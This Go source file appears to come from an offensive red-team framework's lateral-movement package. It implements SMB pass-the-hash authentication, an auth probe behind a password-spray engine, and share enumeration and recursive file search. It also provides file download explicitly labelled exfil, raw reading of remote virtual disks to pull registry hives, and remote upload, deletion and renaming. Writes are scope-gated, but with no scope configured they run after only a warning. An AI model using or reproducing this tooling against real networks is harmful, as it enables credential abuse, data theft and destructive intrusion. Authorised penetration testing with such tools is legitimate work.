package lateral

import (
	"context"
	"encoding/hex"
	"errors"
	"fmt"
	"io"
	"net"
	"path"
	"sort"
	"strconv"
	"strings"
	"time"

	smb2 "github.com/hirochachacha/go-smb2"
)

// smbDialTimeout bounds the TCP connect to the SMB port. The SMB session and
// per-operation deadlines are carried by the caller's context.
const smbDialTimeout = 10 * time.Second

// defaultSMBPort is the standard microsoft-ds port.
const defaultSMBPort = 445

// ShareEntry is one file or directory discovered on a share.
type ShareEntry struct {
	Share string `json:"share"`
	Path  string `json:"path"` // path relative to the share root
	Size  int64  `json:"size"`
	IsDir bool   `json:"dir"`
}

// SMBDialer optionally supplies the underlying TCP transport for an SMB
// connection (e.g. a libp2p `--via` mesh tunnel). addr is "host:port". When a
// SMBCreds carries a nil Dialer, a direct net.Dialer is used. Each call must
// return a fresh connection — spray/recon dial many targets through it.
type SMBDialer func(ctx context.Context, addr string) (net.Conn, error)

// SMBCreds authenticates to a target over NTLMv2. If Hash is set (a 16-byte NT
// hash) it is used for pass-the-hash and Password is ignored.
type SMBCreds struct {
	User     string
	Password string
	Hash     []byte // NT hash for pass-the-hash (overrides Password when non-empty)
	Domain   string
	// Dialer, when non-nil, provides the transport instead of a direct dial —
	// the `--via` mesh-proxy path. The forward peer makes the real SMB
	// connection (OPSEC trade-off documented at the command layer).
	Dialer SMBDialer
}

// SearchOptions controls a recursive share search.
type SearchOptions struct {
	Shares   []string // explicit shares; empty => enumerate all readable shares
	Pattern  string   // glob (*?[]) or case-insensitive substring on the base name; "" => match all
	MaxDepth int      // recursion depth (default 4)
	MaxHits  int      // cap on returned entries (default 500)
}

// SplitHostPort splits an optional "host:port" SMB target, falling back to def
// when no usable port is present. A bare IPv6 address without brackets has no
// parseable port and is returned whole.
//
// It lives here rather than in either command package because both the agent's
// smb command and the recon module's spray need it, and a module may not import
// pkg/command (it links the mesh node). Duplicating the parse in each would let
// the two disagree about which host an SMB operation actually dials; this
// package is the one both already import for the dial itself.
func SplitHostPort(target string, def int) (string, int) {
	h, p, err := net.SplitHostPort(target)
	if err != nil {
		return target, def
	}
	port, err := strconv.Atoi(p)
	if err != nil {
		return target, def
	}
	return h, port
}

// ParseSMBSecret interprets the third smbloot-style credential token:
//   - a 32-hex-char string          -> NT hash (pass-the-hash)
//   - "LM:NT" where NT is 32 hex     -> the NT half as an NT hash (pass-the-hash)
//   - anything else (incl. empty/-)  -> plaintext password
//
// It never logs or echoes the secret; callers must keep it out of audit trails.
func ParseSMBSecret(secret string) (password string, hash []byte) {
	s := strings.TrimSpace(secret)
	if s == "-" { // explicit "no secret" sentinel for null/guest sessions
		return "", nil
	}
	if i := strings.LastIndex(s, ":"); i >= 0 {
		if nt := s[i+1:]; isNTHash(nt) {
			h, _ := hex.DecodeString(nt)
			return "", h
		}
	}
	if isNTHash(s) {
		h, _ := hex.DecodeString(s)
		return "", h
	}
	return secret, nil
}

func isNTHash(s string) bool {
	if len(s) != 32 {
		return false
	}
	_, err := hex.DecodeString(s)
	return err == nil
}

// matchName reports whether name matches pattern. A pattern containing glob
// metacharacters (*?[) is matched with path.Match; otherwise it is a
// case-insensitive substring test. An empty pattern matches everything.
func matchName(pattern, name string) bool {
	if pattern == "" {
		return true
	}
	p := strings.ToLower(pattern)
	n := strings.ToLower(name)
	if strings.ContainsAny(p, "*?[") {
		if ok, err := path.Match(p, n); err == nil {
			return ok
		}
		return false
	}
	return strings.Contains(n, p)
}

// isSkippableShare skips shares that are not browsable filesystems (the IPC$
// named-pipe share). Admin shares (C$, ADMIN$) remain searchable.
func isSkippableShare(share string) bool {
	return strings.EqualFold(share, "IPC$")
}

// smbConnect dials the target and establishes an authenticated SMB session. The
// returned cleanup closes the session and the underlying connection.
func smbConnect(ctx context.Context, host string, port int, c SMBCreds) (*smb2.Session, func(), error) {
	if port == 0 {
		port = defaultSMBPort
	}
	addr := net.JoinHostPort(host, strconv.Itoa(port))
	var conn net.Conn
	var err error
	if c.Dialer != nil {
		conn, err = c.Dialer(ctx, addr)
	} else {
		conn, err = (&net.Dialer{Timeout: smbDialTimeout}).DialContext(ctx, "tcp", addr)
	}
	if err != nil {
		return nil, nil, fmt.Errorf("dial %s: %w", addr, err)
	}
	init := &smb2.NTLMInitiator{User: c.User, Domain: c.Domain}
	if len(c.Hash) > 0 {
		init.Hash = c.Hash
	} else {
		init.Password = c.Password
	}
	sess, err := (&smb2.Dialer{Initiator: init}).DialContext(ctx, conn)
	if err != nil {
		conn.Close()
		return nil, nil, fmt.Errorf("smb session setup: %w", err)
	}
	sess = sess.WithContext(ctx)
	cleanup := func() {
		sess.Logoff()
		conn.Close()
	}
	return sess, cleanup, nil
}

// SMBAuth attempts an NTLMv2 authentication against the target and reports the
// NTSTATUS the server returned: 0 (STATUS_SUCCESS) on a successful session
// setup, or the server's NT status code on failure (e.g. STATUS_LOGON_FAILURE,
// STATUS_ACCOUNT_LOCKED_OUT). A non-nil error with a zero status indicates a
// transport-level failure (dial/timeout) where no NT status was returned.
//
// It establishes and immediately tears down the session — it is the auth probe
// behind the password-spray engine (pkg/recon). Callers must keep the secret
// out of logs/audit; nothing here logs it.
func SMBAuth(ctx context.Context, host string, port int, c SMBCreds) (uint32, error) {
	_, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		var re *smb2.ResponseError
		if errors.As(err, &re) {
			return re.Code, err
		}
		return 0, err
	}
	cleanup()
	return 0, nil
}

// SMBEnumShares lists the shares exported by the target (MS-SRVS
// NetShareEnumAll via the go-smb2 client), sorted for stable output.
func SMBEnumShares(ctx context.Context, host string, port int, c SMBCreds) ([]string, error) {
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return nil, err
	}
	defer cleanup()
	names, err := sess.ListSharenames()
	if err != nil {
		return nil, fmt.Errorf("enumerate shares: %w", err)
	}
	sort.Strings(names)
	return names, nil
}

// SMBList returns the immediate (non-recursive) contents of dir within share.
// An empty dir lists the share root.
func SMBList(ctx context.Context, host string, port int, c SMBCreds, share, dir string) ([]ShareEntry, error) {
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return nil, err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return nil, fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()

	readDir := cleanDir(dir)
	infos, err := fs.ReadDir(readDir)
	if err != nil {
		return nil, fmt.Errorf("list %s\\%s: %w", share, dir, err)
	}
	var out []ShareEntry
	for _, fi := range infos {
		name := fi.Name()
		if name == "." || name == ".." {
			continue
		}
		out = append(out, ShareEntry{Share: share, Path: relJoin(dir, name), Size: fi.Size(), IsDir: fi.IsDir()})
	}
	return out, nil
}

// SMBSearch walks the requested (or all readable) shares recursively and returns
// entries whose base name matches opts.Pattern. With an empty pattern it is a
// depth-limited tree listing. Shares that cannot be mounted (access denied) and
// directories that cannot be read are skipped rather than aborting the search.
func SMBSearch(ctx context.Context, host string, port int, c SMBCreds, opts SearchOptions) ([]ShareEntry, error) {
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return nil, err
	}
	defer cleanup()

	shares := opts.Shares
	if len(shares) == 0 {
		names, err := sess.ListSharenames()
		if err != nil {
			return nil, fmt.Errorf("enumerate shares: %w", err)
		}
		shares = names
	}
	if opts.MaxDepth <= 0 {
		opts.MaxDepth = 4
	}
	if opts.MaxHits <= 0 {
		opts.MaxHits = 500
	}

	var out []ShareEntry
	for _, sh := range shares {
		if isSkippableShare(sh) {
			continue
		}
		fs, err := sess.Mount(sh)
		if err != nil {
			continue // no access to this share; try the rest
		}
		walkShare(ctx, fs, sh, ".", opts.MaxDepth, opts, &out)
		fs.Umount()
		if len(out) >= opts.MaxHits {
			break
		}
	}
	return out, nil
}

// walkShare recursively lists a mounted share, appending matching entries to
// out until MaxHits is reached. Per-directory read errors (access denied) are
// swallowed so one locked subtree does not abort the whole walk.
func walkShare(ctx context.Context, fs *smb2.Share, share, dir string, depth int, opts SearchOptions, out *[]ShareEntry) {
	if len(*out) >= opts.MaxHits {
		return
	}
	if err := ctx.Err(); err != nil {
		return
	}
	infos, err := fs.ReadDir(cleanDir(dir))
	if err != nil {
		return
	}
	for _, fi := range infos {
		if len(*out) >= opts.MaxHits {
			return
		}
		name := fi.Name()
		if name == "." || name == ".." {
			continue
		}
		rel := relJoin(dir, name)
		if matchName(opts.Pattern, name) {
			*out = append(*out, ShareEntry{Share: share, Path: rel, Size: fi.Size(), IsDir: fi.IsDir()})
		}
		if fi.IsDir() && depth > 1 {
			walkShare(ctx, fs, share, rel, depth-1, opts, out)
		}
	}
}

// SMBCat returns up to maxBytes of a file's content as text (for previewing).
func SMBCat(ctx context.Context, host string, port int, c SMBCreds, share, filePath string, maxBytes int) (string, error) {
	data, err := smbReadFile(ctx, host, port, c, share, filePath, maxBytes)
	if err != nil {
		return "", err
	}
	return string(data), nil
}

// SMBGet returns up to maxBytes of a file's raw content (for exfil/download).
func SMBGet(ctx context.Context, host string, port int, c SMBCreds, share, filePath string, maxBytes int) ([]byte, error) {
	return smbReadFile(ctx, host, port, c, share, filePath, maxBytes)
}

func smbReadFile(ctx context.Context, host string, port int, c SMBCreds, share, filePath string, maxBytes int) ([]byte, error) {
	if maxBytes <= 0 {
		maxBytes = 64 * 1024
	}
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return nil, err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return nil, fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()

	f, err := fs.Open(cleanDir(filePath))
	if err != nil {
		return nil, fmt.Errorf("open %s\\%s: %w", share, filePath, err)
	}
	defer f.Close()
	return io.ReadAll(io.LimitReader(f, int64(maxBytes)))
}

// SMBOpenReaderAt opens a file on a share for random-access reads WITHOUT
// draining it: the returned io.ReaderAt is the live *smb2.File, so only the
// sectors actually requested cross the wire. This is the "no-mount" primitive
// behind vmloot — a multi-GB virtual disk is read surgically (NTFS metadata plus
// the few clusters of the target hive), never mounted and never fully copied.
//
// The caller MUST call the returned close func to release the file, the share
// mount, and the SMB session. The secret in c is never logged.
func SMBOpenReaderAt(ctx context.Context, host string, port int, c SMBCreds, share, filePath string) (io.ReaderAt, int64, func(), error) {
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return nil, 0, nil, err
	}
	fs, err := sess.Mount(share)
	if err != nil {
		cleanup()
		return nil, 0, nil, fmt.Errorf("mount %s: %w", share, err)
	}
	f, err := fs.Open(cleanDir(filePath))
	if err != nil {
		fs.Umount()
		cleanup()
		return nil, 0, nil, fmt.Errorf("open %s\\%s: %w", share, filePath, err)
	}
	var size int64
	if fi, statErr := f.Stat(); statErr == nil {
		size = fi.Size()
	}
	closer := func() {
		f.Close()
		fs.Umount()
		cleanup()
	}
	return f, size, closer, nil
}

// scopeAllows enforces the operator's target allowlist on write/destructive SMB
// operations (P5 blast-radius). A nil guard means no scope was configured — the
// operation is allowed but the command layer emits a warning (warnings-not-
// refusals). A non-nil guard is default-deny: an out-of-scope host is refused.
func scopeAllows(guard *ScopeGuard, host string) error {
	if guard == nil {
		return nil // no scope set; command layer warns
	}
	if !guard.Allows(host) {
		return fmt.Errorf("target %q is out of scope (default-deny; add it to the engagement scope)", host)
	}
	return nil
}

// SMBStat returns metadata for a single file or directory on a share. The
// returned ShareEntry.Path echoes the requested path (share-relative).
func SMBStat(ctx context.Context, host string, port int, c SMBCreds, share, filePath string) (ShareEntry, error) {
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return ShareEntry{}, err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return ShareEntry{}, fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()

	fi, err := fs.Stat(cleanDir(filePath))
	if err != nil {
		return ShareEntry{}, fmt.Errorf("stat %s\\%s: %w", share, filePath, err)
	}
	return ShareEntry{Share: share, Path: cleanDir(filePath), Size: fi.Size(), IsDir: fi.IsDir()}, nil
}

// SMBPut streams the content of r into remotePath on a share, creating (or
// truncating) the file, and returns the number of bytes written. It streams via
// *smb2.File.ReadFrom rather than buffering the whole payload — a multi-MB tool
// transfer never fully materialises in memory. Scope-gated (write op).
func SMBPut(ctx context.Context, host string, port int, c SMBCreds, share, remotePath string, r io.Reader, guard *ScopeGuard) (int64, error) {
	if err := scopeAllows(guard, host); err != nil {
		return 0, err
	}
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return 0, err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return 0, fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()

	f, err := fs.Create(cleanDir(remotePath))
	if err != nil {
		return 0, fmt.Errorf("create %s\\%s: %w", share, remotePath, err)
	}
	n, err := f.ReadFrom(r)
	if cerr := f.Close(); err == nil {
		err = cerr
	}
	if err != nil {
		return n, fmt.Errorf("write %s\\%s: %w", share, remotePath, err)
	}
	return n, nil
}

// SMBMkdir creates dirPath on a share, including any missing parents. Scope-gated.
func SMBMkdir(ctx context.Context, host string, port int, c SMBCreds, share, dirPath string, guard *ScopeGuard) error {
	if err := scopeAllows(guard, host); err != nil {
		return err
	}
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()
	if err := fs.MkdirAll(cleanDir(dirPath), 0o755); err != nil {
		return fmt.Errorf("mkdir %s\\%s: %w", share, dirPath, err)
	}
	return nil
}

// SMBRemove deletes a single file on a share. Scope-gated (destructive op).
func SMBRemove(ctx context.Context, host string, port int, c SMBCreds, share, filePath string, guard *ScopeGuard) error {
	if err := scopeAllows(guard, host); err != nil {
		return err
	}
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()
	if err := fs.Remove(cleanDir(filePath)); err != nil {
		return fmt.Errorf("remove %s\\%s: %w", share, filePath, err)
	}
	return nil
}

// SMBRemoveDir deletes dirPath on a share. With recursive=false it removes only
// an empty directory (a non-empty one errors, mirroring rmdir); with
// recursive=true it removes the whole subtree. Scope-gated (destructive op).
func SMBRemoveDir(ctx context.Context, host string, port int, c SMBCreds, share, dirPath string, recursive bool, guard *ScopeGuard) error {
	if err := scopeAllows(guard, host); err != nil {
		return err
	}
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()
	target := cleanDir(dirPath)
	if recursive {
		if err := fs.RemoveAll(target); err != nil {
			return fmt.Errorf("rmdir -r %s\\%s: %w", share, dirPath, err)
		}
		return nil
	}
	if err := fs.Remove(target); err != nil {
		return fmt.Errorf("rmdir %s\\%s: %w", share, dirPath, err)
	}
	return nil
}

// SMBRename moves/renames oldPath to newPath within the same share. Scope-gated.
func SMBRename(ctx context.Context, host string, port int, c SMBCreds, share, oldPath, newPath string, guard *ScopeGuard) error {
	if err := scopeAllows(guard, host); err != nil {
		return err
	}
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()
	if err := fs.Rename(cleanDir(oldPath), cleanDir(newPath)); err != nil {
		return fmt.Errorf("rename %s\\%s -> %s: %w", share, oldPath, newPath, err)
	}
	return nil
}

// SMBDirSize recursively sums the byte size and file count of dir within share
// (a "du"). Directories that cannot be read (access denied) are skipped rather
// than aborting the walk, so the result is a best-effort total. This is a read
// op and is not scope-gated.
func SMBDirSize(ctx context.Context, host string, port int, c SMBCreds, share, dir string) (int64, int, error) {
	sess, cleanup, err := smbConnect(ctx, host, port, c)
	if err != nil {
		return 0, 0, err
	}
	defer cleanup()
	fs, err := sess.Mount(share)
	if err != nil {
		return 0, 0, fmt.Errorf("mount %s: %w", share, err)
	}
	defer fs.Umount()
	var total int64
	var files int
	smbWalkSize(ctx, fs, cleanDir(dir), &total, &files)
	return total, files, nil
}

// smbWalkSize accumulates byte size and file count under dir, swallowing
// per-directory read errors so one locked subtree does not abort the total.
func smbWalkSize(ctx context.Context, fs *smb2.Share, dir string, total *int64, files *int) {
	if err := ctx.Err(); err != nil {
		return
	}
	infos, err := fs.ReadDir(dir)
	if err != nil {
		return
	}
	for _, fi := range infos {
		name := fi.Name()
		if name == "." || name == ".." {
			continue
		}
		child := path.Join(dir, name)
		if dir == "." {
			child = name
		}
		if fi.IsDir() {
			smbWalkSize(ctx, fs, child, total, files)
			continue
		}
		*total += fi.Size()
		*files++
	}
}

// cleanDir normalises a share-relative path for go-smb2, mapping the empty path
// to the share root (".") and stripping any leading slashes.
func cleanDir(dir string) string {
	d := strings.TrimLeft(strings.ReplaceAll(dir, "\\", "/"), "/")
	if d == "" {
		return "."
	}
	return path.Clean(d)
}

// relJoin builds a share-relative path, treating "." / "" as the root.
func relJoin(dir, name string) string {
	d := strings.TrimLeft(strings.ReplaceAll(dir, "\\", "/"), "/")
	if d == "" || d == "." {
		return name
	}
	return path.Join(d, name)
}
